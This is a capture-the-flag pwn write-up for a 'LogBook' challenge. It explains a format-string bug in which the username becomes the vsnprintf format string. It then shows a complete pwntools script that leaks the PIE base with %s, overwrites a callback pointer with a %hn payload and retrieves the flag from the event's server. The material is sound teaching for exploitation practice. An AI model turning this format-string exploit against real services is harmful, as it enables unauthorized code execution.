# LogBook — Pwn Write-up

| Information | Details |
|---|---|
| Event | N0v4CTF |
| Category | Pwn |
| Difficulty | Medium |
| Attachment | `logbook.zip` (binary, `libc.so.6`, loader, dummy `flag.txt`) |
| Flag format | `NVR{...}` |
| Author | HackAash |

## Summary

A menu-driven note/report tool passes the saved username to `vsnprintf` as the format string, with the address of an internal callback pointer (`0x4010`) as the only vararg. Using `%s` we leak the PIE base, and using `%hn` we overwrite the low 16 bits of that callback so the subsequent `call rax` lands on the hidden `read_flag()` function.

## Solution

### Step 1: Identify the callback and the format-string bug

Binary protections: PIE, Full RELRO, NX, stack canary, CET (SHSTK/IBT). The `Generate report` routine (offset `0x1626`) does:

```asm
lea  rax, [rip+0x29c8]   # 0x4010
mov  rsi, rax            # first vararg = 0x4010
lea  rax, [rip+0x29e6]   # 0x4040 = username buffer
mov  rdi, rax            # format string = username
call 0x13f0              # vsnprintf(buf, 0x100, username, ...) then printf("[LOG] %s")

mov  rax, [rip+0x29a2]   # 0x4010
call rax                 # indirect call through the pointer at 0x4010
```

The pointer at `0x4010` is relocated at load time to `base + 0x12e9` (the welcome function). The hidden function at `base + 0x132a` opens and prints `flag.txt`. Since the username is used as a format string, `%n`/`%hn` writes to `0x4010`, redirecting the callback.

`vsnprintf` is bounded to `0x100` bytes, but glibc's `%n` still counts the full untruncated output, so a large field width can set an arbitrary 16-bit count.

### Step 2: Leak PIE base, then redirect the callback

`%s` dereferences `0x4010` and prints the callback bytes (`base+0x12e9`) until the NUL, which recovers the PIE base. Then `%1$<target>c%1$hn` writes `target = (base + 0x132a) & 0xffff` into `0x4010`, so the callback becomes `base + 0x132a` and `call rax` prints the flag. (If `base_low16 + 0x132a` carries past 16 bits — roughly 1/16 of ASLR bases — reconnect; the script handles this.)

```python
#!/usr/bin/env python3
from pwn import *
import hashlib, re

context.arch = 'amd64'
HOST, PORT = '34.87.191.188', 9003
ZEROS = '00000'          # proof-of-work difficulty: sha256(prefix + X) starts with 00000

def solve_pow(prefix):
    i = 0
    while True:
        x = str(i).encode()
        if hashlib.sha256(prefix + x).hexdigest().startswith(ZEROS):
            return x
        i += 1

def set_user(p, s):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'Enter username: ', s)

def report(p):
    p.sendlineafter(b'> ', b'3')

for _ in range(30):
    try:
        p = remote(HOST, PORT)

        # --- proof-of-work gate ---
        prompt = p.recvuntil(b'X = ')
        prefix = re.search(rb"sha256\('([0-9a-f]+)' \+ X\)", prompt).group(1)
        p.sendline(solve_pow(prefix))

        # --- 1. leak PIE base: %s prints the callback bytes at 0x4010 ---
        set_user(p, b'%s')
        report(p)
        data = p.recvuntil(b'\n')
        leak = data.split(b'[LOG] ', 1)[1].split(b'\n')[0]
        ptr = u64(leak[:6].ljust(8, b'\x00'))
        base = ptr - 0x12e9
        assert base & 0xfff == 0, hex(base)
        log.info('PIE base = %#x', base)

        # --- 2. overwrite low 16 bits of 0x4010 -> read_flag() at base+0x132a ---
        if (base & 0xffff) + 0x132a >= 0x10000:
            log.warning('ASLR carry case, reconnecting')
            p.close()
            continue
        target = (base + 0x132a) & 0xffff
        payload = ('%%1$%dc%%1$hn' % target).encode()
        log.info('payload  = %r', payload)
        set_user(p, payload)
        report(p)

        out = p.recvrepeat(3)
        print(re.search(rb'NVR\{[^}]*\}', out).group(0).decode())
        p.close()
        break
    except Exception as e:
        log.warning('attempt failed: %r', e)
        try:
            p.close()
        except Exception:
            pass
```

Observed output:

```
[*] PIE base = 0x5621fee62000
[*] payload  = b'%1$13098c%1$hn'
NVR{r3p0rt_cb_r3d1r3ct3d_success}
```

## Flag

```
NVR{r3p0rt_cb_r3d1r3ct3d_success}
```
